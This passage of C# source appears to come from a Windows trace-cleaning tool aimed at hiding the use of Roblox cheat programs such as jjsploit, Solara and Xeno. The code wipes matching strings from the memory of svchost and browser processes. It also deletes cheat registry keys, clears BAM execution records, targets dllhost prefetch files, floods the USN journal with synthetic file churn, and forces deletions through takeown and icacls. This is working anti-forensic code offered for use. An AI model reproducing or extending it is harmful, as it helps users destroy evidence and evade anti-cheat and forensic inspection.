            if (s.EndsWith(".exe", StringComparison.OrdinalIgnoreCase))
                s = s.Substring(0, s.Length - 4);
            return s;
        }

        /// <summary>Returns true if <paramref name="processName"/> (image name, with or without .exe) is on the raw-wipe allowlist.</summary>
        public static bool IsWipeMemoryRawProcessAllowed(string processName)
        {
            string n = NormalizeRawWipeProcessName(processName);
            return !string.IsNullOrEmpty(n) && WipeMemoryRawAllowlist.Contains(n);
        }

        /// <summary>
        /// Scans process memory for <paramref name="searchTerm"/> and null-wipes matches.
        /// If <paramref name="processName"/> is omitted, scans only running allowlisted processes.
        /// If <paramref name="processId"/> is provided, processName must be provided too.
        /// </summary>
        public static bool WipeMemoryString(string searchTerm, string processName = null, int? processId = null)
        {
            string term = (searchTerm ?? "").Trim();
            if (term.Length < 2)
            {
                Logger.Fail("WIPE_STR  Rejected — search term too short.");
                return false;
            }

            string wantedProcess = NormalizeRawWipeProcessName(processName);
            if (processId.HasValue && processId.Value > 0 && string.IsNullOrEmpty(wantedProcess))
            {
                Logger.Fail("WIPE_STR  Rejected — PID requires a process name.");
                return false;
            }
            if (!string.IsNullOrEmpty(wantedProcess) && !IsWipeMemoryRawProcessAllowed(wantedProcess))
            {
                Logger.Fail("WIPE_STR  Rejected — process not allowlisted: " + processName);
                return false;
            }

            var targets = new List<Process>();
            try
            {
                if (processId.HasValue && processId.Value > 0)
                {
                    Process p;
                    try { p = Process.GetProcessById(processId.Value); }
                    catch (Exception ex)
                    {
                        Logger.Fail("WIPE_STR  PID " + processId.Value + " not accessible: " + ex.Message);
                        return false;
                    }

                    string actual = NormalizeRawWipeProcessName(p.ProcessName);
                    if (!string.Equals(actual, wantedProcess, StringComparison.OrdinalIgnoreCase))
                    {
                        Logger.Fail("WIPE_STR  PID " + processId.Value + " is \"" + actual + "\", expected \"" + wantedProcess + "\"");
                        p.Dispose();
                        return false;
                    }
                    targets.Add(p);
                }
                else if (!string.IsNullOrEmpty(wantedProcess))
                {
                    Process[] named;
                    try { named = Process.GetProcessesByName(wantedProcess); }
                    catch (Exception ex)
                    {
                        Logger.Fail("WIPE_STR  Cannot enumerate process \"" + wantedProcess + "\": " + ex.Message);
                        return false;
                    }

                    if (named == null || named.Length == 0)
                    {
                        Logger.Fail("WIPE_STR  Process not found: " + wantedProcess);
                        return false;
                    }
                    targets.AddRange(named);
                }
                else
                {
                    foreach (string allowedProcess in WipeMemoryRawAllowlist)
                    {
                        Process[] named;
                        try { named = Process.GetProcessesByName(allowedProcess); }
                        catch { continue; }
                        if (named != null && named.Length > 0)
                            targets.AddRange(named);
                    }
                }

                if (targets.Count == 0)
                {
                    Logger.Fail("WIPE_STR  No target processes found.");
                    return false;
                }

                int scanned = 0, withHits = 0, hits = 0, errors = 0;
                Logger.Mem("WIPE_STR  search=\"" + term + "\" targets=" + targets.Count +
                           (string.IsNullOrEmpty(wantedProcess) ? " scope=allowlist" : " process=" + wantedProcess));

                foreach (var p in targets)
                {
                    try
                    {
                        scanned++;
                        var args = new MemoryCleaner.CliArgs
                        {
                            searchterm = new List<string> { term },
                            prepostfix = 10,
                            delay = 0,
                            mode = "stdio"
                        };

                        var found = MemoryCleaner.memScanString(p, args);
                        if (found.Count > 0)
                        {
                            withHits++;
                            hits += found.Count;
                            MemoryCleaner.ReplaceStringInProcessMemory(p, found);
                        }
                    }
                    catch (Exception ex)
                    {
                        errors++;
                        Logger.Mem("WIPE_STR  ERROR  pid=" + p.Id + ": " + ex.Message);
                    }
                    finally
                    {
                        try { p.Dispose(); } catch { }
                    }
                }

                Logger.Mem("WIPE_STR  summary scanned=" + scanned + " with_hits=" + withHits +
                           " hits=" + hits + " errors=" + errors);
                return scanned > 0 && (scanned - errors) > 0;
            }
            catch (Exception ex)
            {
                Logger.Fail("WIPE_STR  Exception: " + ex.Message);
                return false;
            }
        }

        /// <summary>
        /// Wipes <paramref name="length"/> bytes at the given absolute address inside the target process.
        /// <paramref name="processId"/> (optional): use for svchost / browsers with multiple PIDs; must match <paramref name="processName"/>.
        /// </summary>
        public static bool WipeMemoryRaw(string processName, long address, int length, int? processId = null)
        {
            if (!IsWipeMemoryRawProcessAllowed(processName))
            {
                Logger.Fail("WIPE_RAW  Rejected — invalid process name: " + processName);
                return false;
            }
            string want = NormalizeRawWipeProcessName(processName);
            if (length < 1 || length > 4096)
            {
                Logger.Fail("WIPE_RAW  Rejected — length out of range: " + length);
                return false;
            }

            Process process = null;
            try
            {
                if (processId.HasValue && processId.Value > 0)
                {
                    try { process = Process.GetProcessById(processId.Value); }
                    catch (Exception ex)
                    {
                        Logger.Fail("WIPE_RAW  PID " + processId.Value + " not accessible: " + ex.Message);
                        return false;
                    }

                    string actual = NormalizeRawWipeProcessName(process.ProcessName);
                    if (!string.Equals(actual, want, StringComparison.OrdinalIgnoreCase))
                    {
                        Logger.Fail("WIPE_RAW  PID " + processId.Value + " is \"" + actual + "\", expected \"" + want + "\"");
                        process.Dispose();
                        process = null;
                        return false;
                    }
                }
                else
                {
                    process = MemoryCleaner.GetProcessByName(want);
                    if (process == null)
                    {
                        Logger.Fail("WIPE_RAW  Process not found: " + want);
                        return false;
                    }
                }

                string tag = want + " (pid " + process.Id + ")";
                Logger.Mem("WIPE_RAW  " + tag + " @ 0x" + address.ToString("X") + "  len=" + length);

                const int PROCESS_ALL = 0x1F0FFF;
                IntPtr hProcess = MemoryCleaner.OpenProcess(
                    PROCESS_ALL, false, process.Id);
                if (hProcess == IntPtr.Zero)
                {
                    Logger.Fail("WIPE_RAW  OpenProcess failed (error " +
                                Marshal.GetLastWin32Error() + ")");
                    return false;
                }

                try
                {
                    byte[] zeros = new byte[length];
                    const uint PAGE_READWRITE = 0x04;

                    MemoryCleaner.VirtualProtectEx(
                        hProcess, (IntPtr)address, (uint)length, PAGE_READWRITE, out uint oldProtect);

                    MemoryCleaner.WriteProcessMemory(
                        hProcess, (IntPtr)address, zeros, (uint)length, out int written);

                    MemoryCleaner.VirtualProtectEx(
                        hProcess, (IntPtr)address, (uint)length, oldProtect, out _);

                    bool ok = written == length;
                    if (ok) Logger.Mem("WIPE_RAW  ✓ zeroed " + written + "B @ 0x" + address.ToString("X") + " in " + tag);
                    else Logger.Fail("WIPE_RAW  partial write — " + written + "/" + length + "B");
                    return ok;
                }
                catch (Exception ex)
                {
                    Logger.Fail("WIPE_RAW  Exception: " + ex.Message);
                    return false;
                }
                finally
                {
                    MemoryCleaner.CloseHandle(hProcess);
                }
            }
            finally
            {
                process?.Dispose();
            }
        }

        // ════════════════════════════════════════════════════════════════════════
        // PRIVATE HELPERS — all logging happens here
        // ════════════════════════════════════════════════════════════════════════

        /// <summary>
        /// Recursively deletes a directory and all its contents.
        /// Logs each file deleted; on failure falls back to file-by-file with individual error logs.
        /// </summary>
        private static void DeleteRecursive(string dir)
        {
            if (!Directory.Exists(dir)) return;
            try
            {
                Directory.Delete(dir, true);
                Logger.File("RMDIR  " + dir + " (recursive)");
            }
            catch
            {
                // Fast path failed — walk the tree manually so as many files as possible get wiped
                try
                {
                    foreach (var f in Directory.GetFiles(dir, "*", SearchOption.AllDirectories))
                        try   { File.Delete(f); Logger.File("DEL    " + f); }
                        catch { Logger.File("SKIP   " + f + " (locked)"); }
                    Directory.Delete(dir, true); // retry after files cleared
                }
                catch { }
            }
        }

        /// <summary>Delete every file in a directory (non-recursive). Logs each op.</summary>
        private static void DeleteDirFiles(string dir, string pattern = "*")
        {
            if (!Directory.Exists(dir)) return;
            try
            {
                foreach (var f in Directory.GetFiles(dir, pattern))
                {
                    try   { File.Delete(f); Logger.File("DEL    " + f); }
                    catch { Logger.File("SKIP   " + f + " (locked)"); }
                }
            }
            catch { }
        }

        /// <summary>
        /// Deletes a file with retries, then schedules deletion at next reboot if still locked (requires admin).
        /// </summary>
        private static bool DeleteSingleFileWithRebootFallback(string path, int attempts = 6, int delayMs = 400)
        {
            if (!File.Exists(path)) return true;
            for (int i = 0; i < attempts; i++)
            {
                try
                {
                    File.Delete(path);
                    Logger.File("DEL    " + path);
                    return true;
                }
                catch
                {
                    if (i < attempts - 1) Thread.Sleep(delayMs);
                }
            }
            // ACL denial (e.g. TrustedInstaller) — needs elevated cleaner.
            string quoted = "\"" + path + "\"";
            RunCmd("/c takeown /f " + quoted + " /a", "takeown file");
            RunCmd("/c icacls " + quoted + " /grant Administrators:F", "icacls grant Administrators");
            try
            {
                File.Delete(path);
                Logger.File("DEL    " + path);
                return true;
            }
            catch { }
            if (MoveFileEx(path, null, MOVEFILE_DELAY_UNTIL_REBOOT))
            {
                Logger.File("REBOOT " + path + " (delete at next restart)");
                return true;
            }
            Logger.File("SKIP   " + path + " (locked)");
            return false;
        }

        /// <summary>
        /// Removes a directory tree with retries, recursive takeown/icacls, then schedules delete at next reboot.
        /// </summary>
        private static bool DeleteDirectoryWithRebootFallback(string dir, int attempts = 5, int delayMs = 500)
        {
            if (!Directory.Exists(dir)) return true;
            for (int i = 0; i < attempts; i++)
            {
                try
                {
                    Directory.Delete(dir, true);
                    Logger.File("RMDIR  " + dir + " (recursive)");
                    return true;
                }
                catch
                {
                    if (i < attempts - 1) Thread.Sleep(delayMs);
                }
            }
            string quoted = "\"" + dir + "\"";
            RunCmd("/c takeown /f " + quoted + " /r /d y", "takeown directory tree");
            RunCmd("/c icacls " + quoted + " /grant Administrators:F /t", "icacls directory tree");
            try
            {
                Directory.Delete(dir, true);
                Logger.File("RMDIR  " + dir + " (recursive)");
                return true;
            }
            catch { }
            if (MoveFileEx(dir, null, MOVEFILE_DELAY_UNTIL_REBOOT))
            {
                Logger.File("REBOOT " + dir + " (delete at next restart)");
                return true;
            }
            Logger.File("SKIP   " + dir + " (locked)");
            return false;
        }

        /// <summary>Delete a single file or directory. Logs the result.</summary>
        private static bool DeleteSingleFile(string path)
        {
            if (File.Exists(path))
            {
                try   { File.Delete(path); Logger.File("DEL    " + path); return true; }
                catch { Logger.File("SKIP   " + path + " (locked)"); return false; }
            }
            if (Directory.Exists(path))
            {
                try   { Directory.Delete(path, true); Logger.File("RMDIR  " + path); return true; }
                catch { Logger.File("SKIP   " + path + " (locked)"); return false; }
            }
            return true; // nothing to delete = success
        }

        private static void DeleteIfExists(string path)
        {
            if (File.Exists(path))
                try { File.Delete(path); Logger.File("DEL    " + path); } catch { Logger.File("SKIP   " + path + " (locked)"); }
            else if (Directory.Exists(path))
                try { Directory.Delete(path, true); Logger.File("RMDIR  " + path); } catch { Logger.File("SKIP   " + path + " (locked)"); }
        }

        /// <summary>Delete a registry sub-key tree. Logs if the key existed and was removed.</summary>
        private static void DeleteRegSubKey(RegistryKey root, string path)
        {
            try
            {
                // Check existence before attempting deletion (DeleteSubKeyTree with false never throws for missing keys)
                using (var check = root.OpenSubKey(path))
                {
                    if (check == null) return;
                }
                root.DeleteSubKeyTree(path, false);
                Logger.Reg("DEL    " + RootName(root) + "\\" + path);
            }
            catch { Logger.Reg("SKIP   " + RootName(root) + "\\" + path + " (access denied)"); }
        }

        /// <summary>Delete all values under a registry key. Logs each deleted value.</summary>
        private static void DeleteRegValues(RegistryKey root, string path)
        {
            try
            {
                using (RegistryKey key = root.OpenSubKey(path, true))
                {
                    if (key == null) return;
                    foreach (var name in key.GetValueNames())
                    {
                        try   { key.DeleteValue(name, false); Logger.Reg("VAL    " + RootName(root) + "\\" + path + " → " + name); }
                        catch { }
                    }
                }
            }
            catch { }
        }

        /// <summary>
        /// Clears BAM UserSettings values for SID subkeys ending in "-{sidSuffix}".
        /// Keeps the key itself (and effectively "(Default)") intact.
        /// </summary>
        private static void ClearBamUserSettingsValuesForSidSuffix(string sidSuffix)
        {
            if (string.IsNullOrWhiteSpace(sidSuffix)) return;

            const string bamUserSettingsPath = @"SYSTEM\CurrentControlSet\Services\bam\State\UserSettings";
            string sidEnding = "-" + sidSuffix.Trim();

            try
            {
                using (RegistryKey userSettings = Registry.LocalMachine.OpenSubKey(bamUserSettingsPath, true))
                {
                    if (userSettings == null)
                    {
                        Logger.Reg("SKIP   HKLM\\" + bamUserSettingsPath + " (not found or access denied)");
                        return;
                    }

                    bool matchedAnySid = false;
                    foreach (string sidSubKeyName in userSettings.GetSubKeyNames())
                    {
                        if (!sidSubKeyName.EndsWith(sidEnding, StringComparison.OrdinalIgnoreCase))
                            continue;

                        matchedAnySid = true;
                        try
                        {
                            using (RegistryKey sidKey = userSettings.OpenSubKey(sidSubKeyName, true))
                            {
                                if (sidKey == null)
                                {
                                    Logger.Reg("SKIP   HKLM\\" + bamUserSettingsPath + "\\" + sidSubKeyName + " (open denied)");
                                    continue;
                                }

                                int deleted = 0;
                                foreach (string valueName in sidKey.GetValueNames())
                                {
                                    // "(Default)" is unnamed; avoid touching empty names defensively.
                                    if (string.IsNullOrEmpty(valueName)) continue;
                                    try
                                    {
                                        sidKey.DeleteValue(valueName, false);
                                        deleted++;
                                        Logger.Reg("VAL    HKLM\\" + bamUserSettingsPath + "\\" + sidSubKeyName + " → " + valueName);
                                    }
                                    catch { }
                                }
                                Logger.Reg("BAM    HKLM\\" + bamUserSettingsPath + "\\" + sidSubKeyName + " cleared " + deleted + " value(s)");
                            }
                        }
                        catch
                        {
                            Logger.Reg("SKIP   HKLM\\" + bamUserSettingsPath + "\\" + sidSubKeyName + " (access denied)");
                        }
                    }

                    if (!matchedAnySid)
                        Logger.Reg("SKIP   HKLM\\" + bamUserSettingsPath + " (no SID ending with " + sidEnding + ")");
                }
            }
            catch
            {
                Logger.Reg("SKIP   HKLM\\" + bamUserSettingsPath + " (access denied)");
            }
        }

        private static readonly string[] RobloxCheatRegSearchTerms =
        {
            "solara", "jjsploit", "bootstrappernew", "xeno"
        };

        /// <summary>
        /// Removes known Roblox-cheat registry artifacts and value data that contain
        /// common marker strings.
        /// </summary>
        private static void CleanRobloxCheatRegistryArtifacts()
        {
            // Exact artifact keys
            DeleteRegSubKey(Registry.CurrentUser, @"Software\wearedevs\jjsploit");
            DeleteRegSubKey(Registry.LocalMachine,
                @"SOFTWARE\Microsoft\Windows\CurrentVersion\Installer\UserData\S-1-5-18\Components\F942F94A19C0F79468FD2B85E5E8677B");

            // Search hotspots provided by user
            DeleteRegMatches(Registry.LocalMachine,
                @"SYSTEM\ControlSet001\Services\SharedAccess\Parameters\FirewallPolicy\FirewallRules",
                recurseSubKeys: false, RobloxCheatRegSearchTerms);
            DeleteRegMatches(Registry.CurrentUser,
                @"Environment",
                recurseSubKeys: false, RobloxCheatRegSearchTerms);
            DeleteRegMatches(Registry.LocalMachine,
                @"SOFTWARE\Microsoft\Tracing",
                recurseSubKeys: true, RobloxCheatRegSearchTerms);
            DeleteRegMatches(Registry.LocalMachine,
                @"SOFTWARE\Microsoft\Windows\CurrentVersion\Installer\Folders",
                recurseSubKeys: false, RobloxCheatRegSearchTerms);
            DeleteRegMatches(Registry.CurrentUser,
                @"Software\Microsoft\Windows\Shell\Bags\1\Desktop",
                recurseSubKeys: false, RobloxCheatRegSearchTerms);
        }

        private static void DeleteRegMatches(
            RegistryKey root,
            string path,
            bool recurseSubKeys,
            string[] terms)
        {
            try
            {
                using (RegistryKey key = root.OpenSubKey(path, true))
                {
                    if (key == null) return;

                    foreach (var valueName in key.GetValueNames().ToArray())
                    {
                        bool matched = false;
                        try
                        {
                            object data = key.GetValue(valueName);
                            matched = ContainsAny(valueName, terms) || ContainsAny(data == null ? "" : data.ToString(), terms);
                        }
                        catch { }

                        if (!matched) continue;
                        try
                        {
                            key.DeleteValue(valueName, false);
                            Logger.Reg("VAL    " + RootName(root) + "\\" + path + " → " + valueName + " (roblox-cheat match)");
                        }
                        catch { }
                    }

                    foreach (var subName in key.GetSubKeyNames().ToArray())
                    {
                        bool subMatched = ContainsAny(subName, terms);
                        if (subMatched)
                        {
                            try
                            {
                                key.DeleteSubKeyTree(subName, false);
                                Logger.Reg("DEL    " + RootName(root) + "\\" + path + "\\" + subName + " (roblox-cheat match)");
                            }
                            catch { }
                            continue;
                        }

                        if (recurseSubKeys)
                            DeleteRegMatches(root, path + "\\" + subName, true, terms);
                    }
                }
            }
            catch { }
        }

        private static bool ContainsAny(string input, string[] terms)
        {
            if (string.IsNullOrEmpty(input)) return false;
            foreach (var term in terms)
                if (input.IndexOf(term, StringComparison.OrdinalIgnoreCase) >= 0)
                    return true;
            return false;
        }

        private const int UsnWorkerIterationBudget = 0x9C40;
        private const int UsnFailSampleLimit = 5;
        private static readonly char[] UsnRandomAlphabet =
            "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789".ToCharArray();
        private static int UsnWorkerCounterSeed = Environment.TickCount & 0x7FFFFFFF;
        private static readonly object UsnWorkerCounterSeedLock = new object();

        private sealed class UsnWorkerResult
        {
            public int Attempted;
            public int Removed;
        }

        private static bool IsTargetDllhostPrefetchName(string name)
        {
            if (string.IsNullOrEmpty(name)) return false;
            string upper = name.ToUpperInvariant();
            if (!upper.StartsWith("DLLHOST.EXE-")) return false;
            if (!upper.EndsWith(".PF")) return false;
            string middle = upper.Substring("DLLHOST.EXE-".Length, upper.Length - "DLLHOST.EXE-".Length - ".PF".Length);
            return middle.Length > 0;
        }

        private sealed class Mt19937
        {
            private const int N = 624;
            private const int M = 397;
            private const uint MATRIX_A = 0x9908B0DFU;
            private const uint UPPER_MASK = 0x80000000U;
            private const uint LOWER_MASK = 0x7FFFFFFFU;

            private readonly uint[] _mt = new uint[N];
            private int _index = N + 1;

            public Mt19937(uint seed)
            {
                Init(seed);
            }

            private void Init(uint seed)
            {
                _mt[0] = seed;
                for (int i = 1; i < N; i++)
                    _mt[i] = (uint)(1812433253U * (_mt[i - 1] ^ (_mt[i - 1] >> 30)) + (uint)i);
                _index = N;
            }

            private void Twist()
            {
                for (int i = 0; i < N; i++)
                {
                    uint x = (_mt[i] & UPPER_MASK) | (_mt[(i + 1) % N] & LOWER_MASK);
                    uint xa = x >> 1;
                    if ((x & 1U) != 0) xa ^= MATRIX_A;
                    _mt[i] = _mt[(i + M) % N] ^ xa;
                }
                _index = 0;
            }

            public uint NextUInt32()
            {
                if (_index >= N) Twist();
                uint y = _mt[_index++];
                y ^= (y >> 11);
                y ^= (y << 7) & 0x9D2C5680U;
                y ^= (y << 15) & 0xEFC60000U;
                y ^= (y >> 18);
                return y;
            }

            public int NextInt(int maxExclusive)
            {
                if (maxExclusive <= 1) return 0;
                return (int)(NextUInt32() % (uint)maxExclusive);
            }
        }

        private static string BuildUsnRandomToken(Mt19937 rng, int length)
        {
            if (length < 1) return "";
            char[] token = new char[length];
            for (int i = 0; i < length; i++)
                token[i] = UsnRandomAlphabet[rng.NextInt(UsnRandomAlphabet.Length)];
            return new string(token);
        }

        private static string BuildUsnWorkerFileName(Mt19937 rng, int prefixValue)
        {
            return prefixValue.ToString() + "." + BuildUsnRandomToken(rng, 6);
        }

        private static int AcquireUsnWorkerBasePrefix(string workerName)
        {
            int next;
            lock (UsnWorkerCounterSeedLock)
            {
                unchecked
                {
                    // Step in a non-trivial window each worker to avoid plain i=0..N naming.
                    UsnWorkerCounterSeed += 4093;
                    if (UsnWorkerCounterSeed < 1000) UsnWorkerCounterSeed = 1000 + (Environment.TickCount & 0x3FFF);
                    next = UsnWorkerCounterSeed;
                }
            }
            unchecked
            {
                int salt = string.IsNullOrEmpty(workerName) ? 0 : workerName.GetHashCode();
                return Math.Abs(next ^ salt);
            }
        }

        private static string ClassifyDeleteException(Exception ex)
        {
            string msg = (ex == null ? "" : ex.Message).ToLowerInvariant();
            if (msg.Contains("used by another process") || msg.Contains("being used")) return "in_use";
            if (msg.Contains("denied") || msg.Contains("permission")) return "access";
            if (msg.Contains("cannot find") || msg.Contains("not find") || msg.Contains("no such file")) return "not_found";
            return "other";
        }

        private static bool TryDeleteWithFallback(string path, out string code, out string detail)
        {
            try
            {
                File.Delete(path);
                code = "ok"; detail = "direct";
                return true;
            }
            catch (Exception ex1)
            {
                code = ClassifyDeleteException(ex1);
                detail = ex1.Message;
                try
                {
                    if (File.Exists(path))
                    {
                        File.SetAttributes(path, FileAttributes.Normal);
                        File.Delete(path);
                        code = "ok"; detail = "chmod+delete";
                        return true;
                    }
                }
                catch (Exception ex2)
                {
                    code = ClassifyDeleteException(ex2);
                    detail = ex2.Message;
                }

                try
                {
                    if (File.Exists(path))
                    {
                        File.Delete(path);
                        code = "ok"; detail = "final-retry";
                        return true;
                    }
                }
                catch (Exception ex3)
                {
                    code = ClassifyDeleteException(ex3);
                    detail = ex3.Message;
                }
                return false;
            }
        }

        private static UsnWorkerResult RunUsnWorker(string workerName, string rootPath)
        {
            var result = new UsnWorkerResult();
            if (string.IsNullOrWhiteSpace(rootPath) || !Directory.Exists(rootPath))
            {
                Logger.File("USN[" + workerName + "] skip missing root: " + rootPath);
                return result;
            }

            string[] allowedExt = { ".tmp", ".log", ".etl", ".bak" };
            var candidates = new List<string>();
            try
            {
                foreach (var path in Directory.GetFiles(rootPath, "*", SearchOption.AllDirectories))
                {
                    string ext = Path.GetExtension(path);
                    if (allowedExt.Contains(ext, StringComparer.OrdinalIgnoreCase))
                        candidates.Add(path);
                }
            }
            catch { }

            if (candidates.Count == 0)
            {
                Logger.File("USN[" + workerName + "] no candidates in " + rootPath);
                return result;
            }

            int access = 0, inUse = 0, notFound = 0, other = 0;
            var samples = new List<string>();
            int basePrefix = AcquireUsnWorkerBasePrefix(workerName);
            uint seed = (uint)(basePrefix ^ Environment.TickCount ^ rootPath.GetHashCode());
            var rng = new Mt19937(seed);

            for (int i = 0; i < UsnWorkerIterationBudget; i++)
            {
                // Existing candidate path attempt
                string target = candidates[i % candidates.Count];
                result.Attempted++;
                if (File.Exists(target))
                {
                    if (TryDeleteWithFallback(target, out string code, out string detail))
                    {
                        result.Removed++;
                    }
                    else
                    {
                        if (code == "access") access++;
                        else if (code == "in_use") inUse++;
                        else if (code == "not_found") notFound++;
                        else other++;
                        if (samples.Count < UsnFailSampleLimit)
                            samples.Add(target + " [" + code + "] " + detail);
                    }
                }

                // Synthetic churn path attempt: <number>.<random6>
                int prefixValue = basePrefix + i;
                string syntheticPath = Path.Combine(rootPath, BuildUsnWorkerFileName(rng, prefixValue));
                try
                {
                    using (File.Create(syntheticPath)) { }
                    if (TryDeleteWithFallback(syntheticPath, out _, out _))
                        result.Removed++;
                }
                catch { }
            }

            Logger.File("USN[" + workerName + "] removed=" + result.Removed +
                        " attempted=" + result.Attempted +
                        " budget=0x" + UsnWorkerIterationBudget.ToString("X") +
                        " candidates=" + candidates.Count);
            if (samples.Count > 0)
            {
                Logger.File("USN[" + workerName + "] fail summary access=" + access +
                            " in_use=" + inUse + " not_found=" + notFound + " other=" + other);
                foreach (var s in samples) Logger.File("USN[" + workerName + "] sample " + s);
            }
            return result;
        }

        // Maximum time we wait for any spawned child process (ms).
        // After this we kill it and move on — cleaner never hangs on a stuck subprocess.
        private const int CmdTimeoutMs = 10_000;

        private static void RunCmd(string args, string label)
        {
            Logger.File("CMD    " + label);
            try
            {
                // Do NOT redirect stdout/stderr when we don't use the output.
                // Redirecting without draining causes a pipe-buffer deadlock once
                // the child writes more than ~4 KB.
                var p = Process.Start(new ProcessStartInfo("cmd.exe", args)
                {
                    CreateNoWindow  = true,
                    UseShellExecute = false,
                });
                if (p == null) return;
                if (!p.WaitForExit(CmdTimeoutMs))
                {
                    try { p.Kill(); } catch { }
                    Logger.Fail("CMD    Timeout (" + CmdTimeoutMs / 1000 + "s) — killed: " + label);
                }
            }
            catch { }
        }

        private static bool RunCmdWithResult(string args, string label)
        {
            Logger.File("CMD    " + label);
            try
            {
                var p = Process.Start(new ProcessStartInfo("cmd.exe", args)
                {
                    CreateNoWindow         = true,
                    UseShellExecute        = false,
                    RedirectStandardOutput = true,
                    RedirectStandardError  = true,
                });
                if (p == null) return false;

                // Start async reads BEFORE WaitForExit.
                // If we read stdout/stderr only after waiting, the child blocks writing
                // once its pipe buffer fills — classic deadlock.
                var outTask = p.StandardOutput.ReadToEndAsync();
                var errTask = p.StandardError.ReadToEndAsync();

                bool finished = p.WaitForExit(CmdTimeoutMs);
                if (!finished)
                {
                    try { p.Kill(); } catch { }
                    Logger.Fail("CMD    Timeout (" + CmdTimeoutMs / 1000 + "s) — killed: " + label);
                    return false;
                }

                string stdout = outTask.Result.Trim();
                string stderr = errTask.Result.Trim();

                bool ok = p.ExitCode == 0;
                if (!string.IsNullOrEmpty(stdout)) Logger.File("OUT    " + stdout);
                if (!ok) Logger.Fail("CMD exit " + p.ExitCode + " — " + label +
                                     (string.IsNullOrEmpty(stderr) ? "" : ": " + stderr));
                return ok;
            }
            catch { return false; }
        }

        private static string RootName(RegistryKey root)
        {
            if (root == Registry.CurrentUser)   return "HKCU";
            if (root == Registry.LocalMachine)  return "HKLM";
            if (root == Registry.ClassesRoot)   return "HKCR";
            return root.Name;
        }
    }
}
